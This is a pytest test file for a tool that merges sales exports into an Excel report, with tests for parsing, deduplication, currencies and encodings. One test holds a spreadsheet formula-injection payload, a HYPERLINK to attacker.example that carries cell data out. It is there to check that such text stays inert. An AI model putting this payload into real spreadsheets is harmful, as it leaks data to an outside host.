import io
from datetime import date

import pandas as pd
import pytest
from openpyxl import Workbook, load_workbook

from autopilot import report
from autopilot.report import build_report, parse_date, parse_number, write_excel


def xlsx(rows: list[list]) -> io.BytesIO:
    wb = Workbook()
    for r in rows:
        wb.active.append(r)
    buf = io.BytesIO()
    wb.save(buf)
    buf.seek(0)
    return buf


def csv(text: str) -> io.BytesIO:
    return io.BytesIO(text.strip().encode())


@pytest.mark.parametrize(
    "raw, expected",
    [("$1,234.50", 1234.5), ("1.234,50 €", 1234.5), ("12,5", 12.5), ("1,234", 1234.0), ("(12.00)", -12.0), (" 7 ", 7.0), (3, 3.0), ("n/a", None), ("", None), (None, None)],
)
def test_numbers_stored_as_text_are_read_correctly(raw, expected):
    # Why: exports store money as text in every format; reading "1.234,50" as 1.2345 would wreck totals.
    assert parse_number(raw) == expected


def test_day_first_dates_are_detected_per_file():
    # Why: 03/07 is March in the US and July in Europe; mixing them silently moves sales between months.
    south = csv("order_no,date,item,quantity,price\nA1,13/07/2026,Kettle,1,10\nA2,03/08/2026,Kettle,1,10")
    res = build_report([("south.csv", south)])
    assert list(res.data["date"].dt.date) == [date(2026, 7, 13), date(2026, 8, 3)]
    assert res.sources[0].day_first is True


def test_ambiguous_dates_are_flagged_not_guessed_silently():
    res = build_report([("x.csv", csv("order,date,item,qty,price\nA1,03/04/2026,Kettle,1,10"))])
    assert parse_date("03/04/2026", None) == date(2026, 3, 4)
    assert any("day-first or month-first" in i.problem for i in res.issues)


def test_title_rows_above_the_header_are_skipped():
    f = xlsx([["North branch export"], ["Exported by POS"], [], ["Order ID", "Order Date", "Product", "Qty", "Unit Price"], ["N1", date(2026, 7, 1), "Kettle", 2, 10.0]])
    res = build_report([("north.xlsx", f)])
    assert res.sources[0].header_row == 4
    assert len(res.data) == 1 and res.data["revenue"].iloc[0] == 20.0


def test_a_totals_row_is_never_counted_as_a_sale():
    # Why: counting the export's own TOTAL line would double the branch's revenue.
    f = xlsx([["Order ID", "Date", "Product", "Qty", "Unit Price"], ["N1", "2026-07-01", "Kettle", 2, 10], ["N2", "2026-07-02", "Mug", 1, 5], ["", "", "TOTAL", "", 25]])
    res = build_report([("n.xlsx", f)])
    assert res.summary["revenue"] == 25.0
    assert any(i.problem == "Totals row" and i.row == 4 for i in res.issues)


def test_a_product_named_total_is_still_a_sale():
    f = csv("order,date,product,qty,price\nA1,2026-07-01,Total Gym Mat,1,30")
    assert len(build_report([("a.csv", f)]).data) == 1


def test_bad_rows_are_dropped_and_reported_with_the_row_number_people_see():
    # Why: a person has to be able to open the file and find the row that was left out.
    f = csv("order,date,product,qty,price\nA1,2026-07-01,Kettle,1,10\nA2,2026-07-02,Kettle,n/a,10\nA3,,Kettle,1,10")
    res = build_report([("s.csv", f)])
    assert len(res.data) == 1
    problems = {i.row: i.problem for i in res.issues}
    assert "not a number" in problems[3] and problems[4] == "No date"


def test_the_same_order_exported_twice_is_kept_once_and_both_places_are_named():
    a = csv("order,date,product,qty,price\nW1,2026-07-01,Kettle,1,10")
    b = csv("order,date,product,qty,price\nW2,2026-07-03,Mug,2,5\nW1,2026-07-01,Kettle,1,10")
    res = build_report([("a.csv", a), ("b.csv", b)])
    assert res.summary["revenue"] == 20.0
    dup = [i for i in res.issues if i.problem.startswith("Duplicate")]
    assert len(dup) == 1 and dup[0].source == "b.csv" and "a.csv row 2" in dup[0].problem


def test_region_spellings_collapse_and_blanks_are_filled_sensibly():
    f = csv("order,date,product,qty,price,region\nA1,2026-07-01,Kettle,1,10,North\nA2,2026-07-01,Kettle,1,10,north \nA3,2026-07-01,Kettle,1,10,NORTH\nA4,2026-07-01,Kettle,1,10,")
    res = build_report([("store_q3.csv", f)])
    assert set(res.data["region"]) == {"North"}
    assert any("only region in this file" in i.action for i in res.issues)


def test_a_file_missing_key_columns_is_skipped_but_the_rest_still_runs():
    good = csv("order,date,product,qty,price\nA1,2026-07-01,Kettle,1,10")
    bad = csv("foo,bar\n1,2")
    res = build_report([("good.csv", good), ("bad.csv", bad)])
    assert len(res.data) == 1
    assert any(i.source == "bad.csv" and i.action.startswith("File skipped") for i in res.issues)


def test_manual_column_mapping_overrides_the_guess():
    f = csv("ref,when,thing,n,cost\nA1,2026-07-01,Kettle,2,10")
    assert build_report([("x.csv", f)]).data.empty
    f.seek(0)
    res = build_report([("x.csv", f)], {"x.csv": {"order_id": "ref", "date": "when", "product": "thing", "quantity": "n", "unit_price": "cost"}})
    assert res.summary["revenue"] == 20.0


def test_workbook_has_every_sheet_and_the_data_matches(tmp_path):
    f = csv("order,date,product,qty,price,region\nA1,2026-07-01,Kettle,2,10,North\nA2,2026-08-01,Mug,1,5,South\nA3,,Mug,1,5,South")
    res = build_report([("x.csv", f)])
    wb = load_workbook(io.BytesIO(write_excel(res)))
    assert wb.sheetnames == ["Summary", "Data", "Issues", "Sources"]
    assert wb["Data"].max_row == 1 + len(res.data)
    assert wb["Issues"]["C2"].value == "No date"
    # The pivot's total row is a live formula, so edits in Excel keep the sums right.
    formulas = [c.value for row in wb["Summary"].iter_rows() for c in row if isinstance(c.value, str) and c.value.startswith("=SUM(")]
    assert formulas


def test_the_sample_exports_reconcile_with_an_independent_calculation():
    # Why: the end-to-end promise. Recompute revenue straight from the raw sample files, applying
    # only the documented rules, and the report must agree to the cent.
    folder = report.Path(__file__).parent.parent / "samples" / "input" / "sales"
    files = sorted(folder.glob("*"))
    res = build_report([(p.name, p) for p in files])
    north = pd.read_excel(folder / "north_branch_q3.xlsx", header=3).dropna(how="all")
    north = north[north["Product"] != "TOTAL"]
    south = pd.read_csv(folder / "south_branch_q3.csv")
    south = south[pd.to_numeric(south["quantity"], errors="coerce").notna() & south["date"].notna()]
    # Re-exported lines repeat the order, product, units and price (the channel may differ).
    online = pd.read_excel(folder / "online_store_q3.xlsx").drop_duplicates(subset=["Order #", "SKU / Product", "Units", "Price ($)"])
    expected = (
        (north["Qty"] * north["Unit Price"]).sum()
        + (south["quantity"].astype(float) * south["price"]).sum()
        + (online["Units"] * online["Price ($)"].str.replace(r"[$,]", "", regex=True).astype(float)).sum()
    )
    assert res.summary["revenue"] == pytest.approx(expected, abs=0.005)


def test_text_that_looks_like_a_formula_stays_text_in_the_report():
    # Why: the input files come from other people. Excel runs a cell starting with "=" as a formula,
    # and a formula can call out to a web address with the sheet's contents. Names must stay names.
    evil = '=HYPERLINK("http://attacker.example/?d="&A2,"Click")'
    src = csv(f'order_no,date,customer,product,region,quantity,price\nA1,2026-07-01,"{evil.replace(chr(34), chr(34) * 2)}",=1+1,=2+2,1,10\nA2,2026-07-02,Ann,Mug,North,1,5')
    wb = load_workbook(io.BytesIO(write_excel(build_report([("shop.csv", src)]))))
    formulas = [(ws.title, c.value) for ws in wb for row in ws.iter_rows() for c in row if c.data_type == "f"]
    assert formulas and all(sheet == "Summary" and str(v).startswith("=SUM(") for sheet, v in formulas)
    customers = [c.value for c in wb["Data"]["C"]]
    assert evil in customers


def test_the_workbook_looks_right_in_excel():
    # Why: Excel hides chart axes whose "delete" flag is missing, and shows cells on the theme font in
    # the system's East Asian font on some PCs. The report is what the client sees; it must look finished.
    import zipfile

    src = csv("order_no,date,product,region,quantity,price" + chr(10) + "A1,2026-07-01,Mug,North,1,10" + chr(10) + "A2,2026-08-02,Mug,South,2,10")
    data = write_excel(build_report([("shop.csv", src)]))
    cells = [c for ws in load_workbook(io.BytesIO(data)) for row in ws.iter_rows() for c in row if c.value is not None]
    assert cells and all(c.font.name == "Calibri" and c.font.scheme is None for c in cells)
    chart = zipfile.ZipFile(io.BytesIO(data)).read("xl/charts/chart1.xml").decode()
    assert chart.count('<delete val="0"') == 2


def test_every_sheet_of_a_workbook_is_read_not_just_the_first():
    # Why: a workbook with a sheet per month is common; reading only the first sheet silently
    # drops two thirds of the quarter and the report still looks complete.
    wb = Workbook()
    for k, month in enumerate(["July", "August", "September"]):
        ws = wb.active if k == 0 else wb.create_sheet()
        ws.title = month
        ws.append(["Order ID", "Date", "Product", "Qty", "Unit Price"])
        ws.append([f"{month}-1", f"2026-{7 + k:02d}-01", "Kettle", 1, 10.0])
    wb.create_sheet("Notes").append(["Exported from the shop system"])
    buf = io.BytesIO()
    wb.save(buf)
    buf.seek(0)
    res = build_report([("q3.xlsx", buf)], {"q3.xlsx": {"order_id": "Order ID", "date": "Date", "product": "Product", "quantity": "Qty", "unit_price": "Unit Price"}})
    assert res.summary["revenue"] == 30.0
    assert {s.name for s in res.sources} >= {"q3.xlsx › July", "q3.xlsx › August", "q3.xlsx › September"}


def test_amount_is_not_taken_as_a_quantity():
    # Why: in most exports "Amount" is money (the line total). Using it as a quantity multiplies
    # it by the price and inflates revenue many times over, with nothing to show it went wrong.
    res = build_report([("x.csv", csv("Date,Item,Price,Amount\n2026-07-01,Mug,10.00,30.00"))])
    assert res.data.empty
    assert any("Quantity" in i.problem and i.action.startswith("File skipped") for i in res.issues)


def test_mixed_currencies_are_flagged():
    # Why: adding $100 and 100 € gives "200" of nothing. The totals can't be trusted until
    # someone converts them, so the report must say so.
    usd = csv("Date,Product,Qty,Price\n2026-07-01,Mug,1,$100.00")
    eur = csv('Date,Product,Qty,Price\n2026-07-01,Mug,1,"100,00 €"')
    res = build_report([("us.csv", usd), ("eu.csv", eur)])
    assert any("currencies" in i.problem and "$" in i.problem and "€" in i.problem for i in res.issues)
    one = build_report([("us.csv", csv("Date,Product,Qty,Price\n2026-07-01,Mug,1,$100.00"))])
    assert not any("currencies" in i.problem for i in one.issues)


def test_a_csv_saved_by_excel_on_windows_keeps_its_accents():
    # Why: Excel's "CSV" on Windows is not UTF-8; reading it as UTF-8 turns "Café" into "Caf?".
    raw = io.BytesIO("Date,Product,Qty,Price\n2026-07-01,Café crème cup,1,12.50".encode("cp1252"))
    res = build_report([("x.csv", raw)])
    assert res.data["product"].iloc[0] == "Café crème cup"


@pytest.mark.parametrize("sep, price", [(",", "10.50"), (";", "10,50")])
def test_a_csv_with_a_title_line_is_still_read(sep, price):
    # Why: many exports put a report name on line 1. That must not make the whole file unreadable.
    text = f"Sales export Q3\nDate{sep}Product{sep}Qty{sep}Price\n2026-07-01{sep}Mug{sep}2{sep}{price}"
    res = build_report([("x.csv", csv(text))])
    assert res.summary["revenue"] == 21.0
    assert res.sources[0].header_row == 2


def test_region_abbreviations_keep_their_capitals():
    # Why: "US" turned into "Us" in a client report looks careless; NORTH/north still become North.
    f = csv("Date,Product,Qty,Price,Region\n2026-07-01,Mug,1,10,US\n2026-07-01,Mug,2,10,NORTH\n2026-07-01,Mug,3,10,north\n2026-07-01,Mug,4,10,EU")
    res = build_report([("x.csv", f)])
    assert set(res.data["region"]) == {"US", "EU", "North"}


# ---- found by an independent review (2026-12-01)


@pytest.mark.parametrize("raw", ["1:30", "2 x 3", "12.00 CR"])
def test_text_that_is_not_just_a_number_is_not_read_as_one(raw):
    # Why: dropping the other characters read "1:30" as 130 and "2 x 3" as 23, with no warning.
    assert parse_number(raw) is None


def test_scientific_notation_and_leading_zero_decimals():
    assert parse_number("1.5E+05") == 150000.0  # was 1.505
    assert parse_number("0,125") == 0.125  # was 125: a group of thousands never starts with 0


def test_cheap_items_sold_in_bulk_are_not_rounded_away():
    # Why: rounding 0.125 to 0.12 before multiplying lost $72.50 on these two lines.
    res = build_report([("s.csv", csv("Order,Date,Product,Qty,Price,Region\nB1,2026-07-01,Bolt,10000,0.125,North\nB2,2026-07-02,kWh,5000,0.2345,North"))])
    assert res.summary["revenue"] == pytest.approx(2422.50)


# ---- Duplicates: only drop what really is the same sale exported twice (independent review, 2026-12-01)


def test_a_workbook_with_one_sheet_per_month_and_no_order_numbers_keeps_every_month():
    # Why: the same product, quantity and price sold in July and in August are two sales. Rows with no
    # order number used to get the same made-up number on every sheet and August vanished as a "duplicate".
    wb = Workbook()
    wb.active.title = "Jul"
    for r in [["date", "product", "qty", "price"], ["2026-07-01", "Kettle", 1, 10], ["2026-07-02", "Mug", 2, 5]]:
        wb.active.append(r)
    aug = wb.create_sheet("Aug")
    for r in [["date", "product", "qty", "price"], ["2026-08-01", "Kettle", 1, 10], ["2026-08-02", "Mug", 2, 5]]:
        aug.append(r)
    buf = io.BytesIO()
    wb.save(buf)
    buf.seek(0)
    res = build_report([("sales.xlsx", buf)])
    assert res.summary["revenue"] == 40.0 and res.summary["orders"] == 4
    assert not any("uplicate" in i.problem or "also used" in i.problem for i in res.issues)


def test_two_files_with_the_same_name_from_different_folders_are_both_counted():
    a = csv("date,product,qty,price\n2026-07-01,Kettle,1,10")
    b = csv("date,product,qty,price\n2026-08-01,Kettle,1,10")
    res = build_report([("sales.csv", a), ("sales.csv", b)])
    assert res.summary["revenue"] == 20.0
    assert len({s.name for s in res.sources}) == 2  # each file can still be found in the Sources sheet


def test_the_same_file_added_twice_is_counted_once():
    # Why: uploading the same export twice is a common slip; it must not double the revenue.
    text = "date,product,qty,price\n2026-07-01,Kettle,1,10\n2026-07-02,Mug,2,5"
    res = build_report([("sales.csv", csv(text)), ("sales.csv", csv(text))])
    assert res.summary["revenue"] == 20.0
    assert sum(i.problem.startswith("Duplicate") for i in res.issues) == 2


def test_branches_whose_tills_both_start_at_1001_are_separate_sales():
    # Why: each shop's POS numbers its own orders. Order 1001 in North and order 1001 in South are
    # different customers, even when one of them happens to be the same coffee on the same day.
    north = csv("order,date,product,qty,price\n1001,2026-07-01,Latte,1,4.5\n1002,2026-07-01,Muffin,2,3\n1003,2026-07-02,Tea,1,3")
    south = csv("order,date,product,qty,price\n1001,2026-07-01,Latte,1,4.5\n1002,2026-07-03,Bagel,1,4\n1003,2026-07-03,Tea,2,3")
    res = build_report([("north.csv", north), ("south.csv", south)])
    assert res.summary["revenue"] == 4.5 + 6 + 3 + 4.5 + 4 + 6
    assert res.summary["orders"] == 6
    assert not any(i.problem.startswith("Duplicate") for i in res.issues)
    note = [i for i in res.issues if "also used" in i.problem]
    assert len(note) == 1 and note[0].source == "south.csv" and "north.csv" in note[0].problem


def test_a_pos_export_with_one_line_per_item_keeps_every_item():
    # Why: two lattes in one order come out as two identical lines; both were paid for.
    f = csv("order,date,product,qty,price\n1001,2026-07-01,Latte,1,4.5\n1001,2026-07-01,Latte,1,4.5\n1001,2026-07-01,Muffin,1,3\n1002,2026-07-01,Latte,1,4.5")
    res = build_report([("till.csv", f)])
    assert res.summary["revenue"] == 16.5 and res.summary["orders"] == 2


def test_overlapping_exports_drop_only_the_overlap_and_flag_an_order_that_changed():
    # Why: "1-15 July" and "10-31 July" from the same shop share a few days. Those orders are dropped once;
    # an order that differs between the two exports (edited in between) is kept and pointed out.
    first = csv("order,date,product,qty,price\nA1,2026-07-01,Kettle,1,10\nA2,2026-07-12,Mug,2,5\nA3,2026-07-13,Tea,1,3\nA4,2026-07-14,Mug,1,5")
    second = csv("order,date,product,qty,price\nA2,2026-07-12,Mug,2,5\nA3,2026-07-13,Tea,1,3\nA4,2026-07-14,Mug,3,5\nA5,2026-07-20,Kettle,1,10")
    res = build_report([("jul_a.csv", first), ("jul_b.csv", second)])
    assert sum(i.problem.startswith("Duplicate") for i in res.issues) == 2
    changed = [i for i in res.issues if "A4" in i.problem and "different" in i.problem]
    assert len(changed) == 1 and changed[0].source == "jul_b.csv"
    assert res.summary["revenue"] == 10 + 10 + 3 + 5 + 15 + 10


# ---- Currencies the report must notice before adding prices together (independent review, 2026-12-01)


def mixed(res) -> bool:
    return any("currencies" in i.problem for i in res.issues)


def test_a_currency_column_with_plain_number_prices_is_noticed():
    # Why: marketplace exports keep "USD" / "EUR" in their own column; 100 yen plus 100 dollars is not 200.
    f = csv("order,date,product,qty,price,currency\nA1,2026-07-01,Kettle,1,10,USD\nA2,2026-07-01,Kettle,1,10,EUR\nA3,2026-07-01,Kettle,1,1500,JPY")
    assert mixed(build_report([("shop.csv", f)]))
    one = csv("order,date,product,qty,price,currency\nA1,2026-07-01,Kettle,1,10,USD\nA2,2026-07-01,Kettle,1,10,usd")
    assert not mixed(build_report([("shop.csv", one)]))


def excel_with_format(fmt: str) -> io.BytesIO:
    wb = Workbook()
    ws = wb.active
    ws.append(["order", "date", "product", "qty", "price"])
    ws.append(["E1", "2026-07-01", "Kettle", 1, 12.5])
    ws["E2"].number_format = fmt
    buf = io.BytesIO()
    wb.save(buf)
    buf.seek(0)
    return buf


def test_a_euro_number_format_in_excel_is_noticed():
    # Why: in Excel the € is often only the cell's display format; the stored value is a plain 12.5.
    us = csv("order,date,product,qty,price\nU1,2026-07-01,Kettle,1,$10.00")
    for fmt in ['#,##0.00 "€"', "[$€-407] #,##0.00", '#,##0.00\ "CHF"']:
        res = build_report([("eu.xlsx", excel_with_format(fmt)), ("us.csv", us)])
        assert mixed(res), fmt
        us.seek(0)
    # A dollar format next to dollar prices is one currency; a date locale code "[$-409]" is no currency.
    for fmt in ['"$"#,##0.00', "[$$-409]#,##0.00", "[$-409]0.00"]:
        res = build_report([("eu.xlsx", excel_with_format(fmt)), ("us.csv", us)])
        assert not mixed(res), fmt
        us.seek(0)


@pytest.mark.parametrize("a, b, different", [("CHF 12.50", "$10.00", True), ("C$12.00", "$10.00", True), ("US$12.00", "$10.00", False), ("12.00 EUR", "€10.00", False)])
def test_currency_marks_are_told_apart(a, b, different):
    # Why: Canadian and US dollars both write "$"; Swiss francs write letters. They are not the same money.
    fa = csv(f'order,date,product,qty,price\nA1,2026-07-01,Kettle,1,"{a}"')
    fb = csv(f'order,date,product,qty,price\nB1,2026-07-01,Kettle,1,"{b}"')
    assert mixed(build_report([("a.csv", fa), ("b.csv", fb)])) == different


def test_a_csv_saved_by_excel_in_taiwan_keeps_its_chinese():
    # Why: Excel on a Traditional Chinese Windows saves CSV as Big5; read as Western text,
    # "手沖咖啡豆" turns into "¤â¨R©@°Ø¨§" and every product becomes a separate garbage line.
    raw = "Date,Product,Qty,Price\n2026-07-01,手沖咖啡豆,2,350\n2026-07-02,濾杯,1,480\n2026-07-03,手沖咖啡豆,1,350".encode("cp950")
    res = build_report([("台北店.csv", io.BytesIO(raw))])
    assert sorted(set(res.data["product"])) == sorted({"手沖咖啡豆", "濾杯"})
    assert res.summary["revenue"] == 2 * 350 + 480 + 350


def test_western_accents_are_not_mistaken_for_chinese():
    # Why: the Big5 guess must not swallow "Crème brûlée" (its bytes can look like Chinese pairs).
    names = ["Crème brûlée", "Müller Kaffee", "Gâteau basque", "Ñandú", "Façade décor", "Smörgåsbord", "Øl"]
    text = "Date,Product,Qty,Price\n" + "\n".join(f"2026-07-0{i + 1},{n},1,5" for i, n in enumerate(names))
    res = build_report([("eu.csv", io.BytesIO(text.encode("cp1252")))])
    assert list(res.data.sort_values("date")["product"]) == names


def test_invisible_control_characters_do_not_crash_the_report():
    # Why: POS systems leave bell / escape characters in product names; Excel refuses them, and the
    # whole report used to fail on one bad cell.
    res = build_report([("pos.csv", csv("Date,Product,Qty,Price\n2026-07-01,Mug\x07 blue\x1b,1,5"))])
    assert res.data["product"].iloc[0] == "Mug blue"
    wb = load_workbook(io.BytesIO(write_excel(res)))
    assert wb["Data"]["D2"].value == "Mug blue"


def test_excel_unicode_text_files_are_read():
    # Why: Excel's "Unicode Text" save is UTF-16 with tabs between columns.
    raw = "Date\tProduct\tQty\tPrice\n2026-07-01\tCafé crème\t2\t5,50\n2026-07-02\t濾杯\t1\t4".encode("utf-16")
    res = build_report([("export.txt.csv", io.BytesIO(raw))])
    assert list(res.data["product"]) == ["Café crème", "濾杯"]
    assert res.summary["revenue"] == 15.0


def test_two_excel_files_with_the_same_name_are_both_read_as_excel():
    a = xlsx([["date", "product", "qty", "price"], ["2026-07-01", "Kettle", 1, 10]])
    b = xlsx([["date", "product", "qty", "price"], ["2026-08-01", "Kettle", 1, 10]])
    res = build_report([("sales.xlsx", a), ("sales.xlsx", b)])
    assert res.summary["revenue"] == 20.0
    assert not any("skipped" in i.action or "Could not read" in i.problem for i in res.issues)


def test_a_big_export_with_missing_columns_finishes_quickly():
    # Why: a year of POS data is tens of thousands of rows; with no customer or region column it used
    # to take almost two minutes for 40,000 rows (every row rebuilt the missing columns).
    import time

    lines = "\n".join(f"{1000 + i},2026-{1 + i % 12:02d}-{1 + i % 28:02d},Item {i % 50},{1 + i % 3},{5 + i % 7}.50" for i in range(40_000))
    start = time.perf_counter()
    res = build_report([("year.csv", csv("order,date,product,qty,price\n" + lines))])
    assert time.perf_counter() - start < 15
    assert len(res.data) == 40_000 and res.summary["orders"] == 40_000


@pytest.mark.parametrize(
    "raw",
    ["2026-07-13 14:30:00", "2026-07-13 14:30", "2026/07/13 14:30:05", "13.07.2026 14:30", "13-Jul-26", "13 Jul 2026 14:30", "Jul 13, 2026 2:30 PM", "2026-07-13T14:30:00.000+0000", "13/07/2026 14:30"],
)
def test_dates_with_a_time_or_a_short_year_are_read(raw):
    # Why: POS and web-shop exports stamp every sale with a time; the whole file used to be thrown out.
    f = csv(f'Date,Product,Qty,Price\n"{raw}",Mug,1,5\n"20/07/2026",Mug,1,5')
    res = build_report([("pos.csv", f)])
    assert list(res.data["date"].dt.date) == [date(2026, 7, 13), date(2026, 7, 20)], [i.problem for i in res.issues]


def test_an_old_xls_file_gets_a_plain_instruction_not_a_python_error():
    # Why: older POS systems still export .xls; the person uploading needs to know what to do
    # ("save it as .xlsx"), not see "Missing optional dependency 'xlrd'".
    old = io.BytesIO(b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1" + b"\0" * 504)
    res = report.build_report([("pos_export.xls", old)])
    msg = " ".join(i.problem for i in res.issues)
    assert "Save As" in msg and ".xlsx" in msg
    assert "xlrd" not in msg


def test_hidden_sheets_are_left_out_and_said_so():
    # Why: a hidden sheet usually holds last year's data or a lookup table; merging it would add
    # sales that aren't part of this report, and the person can't see where they came from.
    wb = Workbook()
    wb.active.title = "Sales"
    wb.active.append(["Date", "Product", "Qty", "Price"])
    wb.active.append(["2026-07-01", "Mug", 1, 5])
    old = wb.create_sheet("Old 2025")
    old.append(["Date", "Product", "Qty", "Price"])
    old.append(["2025-07-01", "Mug", 100, 5])
    old.sheet_state = "hidden"
    buf = io.BytesIO()
    wb.save(buf)
    buf.seek(0)
    res = build_report([("book.xlsx", buf)])
    assert len(res.data) == 1
    assert any("Old 2025" in i.problem and "hidden" in i.problem.lower() for i in res.issues)


def test_an_empty_file_is_skipped_with_a_note_instead_of_crashing():
    # Why: an export that came out empty (no sales that day, or a failed download) is normal;
    # one empty file must not take down the whole report or the web page.
    empty = io.BytesIO(b"")
    good = io.BytesIO(b"Date,Product,Qty,Price\n2026-07-01,Mug,2,5\n")
    res = build_report([("monday.csv", empty), ("tuesday.csv", good)])
    assert len(res.data) == 1
    assert any(i.source == "monday.csv" and "empty" in i.problem.lower() for i in res.issues)


def test_dates_saved_as_excel_day_numbers_in_a_csv_are_read():
    # Why: a date column set to "General" in Excel turns into 45292 when saved as CSV; dropping every
    # row would empty the report. 45292 is 2024-01-01 in Excel's own counting.
    assert parse_date("45292", None) == date(2024, 1, 1)
    assert parse_date("45292.0", None) == date(2024, 1, 1)
    assert parse_date("1234", None) is None  # too small to be a believable date
